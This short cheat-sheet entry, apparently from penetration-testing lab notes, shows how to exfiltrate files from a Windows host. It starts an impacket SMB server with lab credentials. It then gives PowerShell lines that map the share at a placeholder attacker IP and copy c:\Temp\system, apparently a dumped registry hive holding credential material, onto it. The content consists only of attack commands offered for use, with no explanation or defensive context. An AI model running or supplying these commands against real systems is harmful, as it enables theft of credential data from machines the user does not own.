# impacket-smbserver

```shell
impacket-smbserver share $(pwd) -smb2support -username lab -password lab
```

```powershell
```powershell
net use Z: \\{attacker_ip}\share /user:lab lab
copy c:\Temp\system Z:\ 
```
```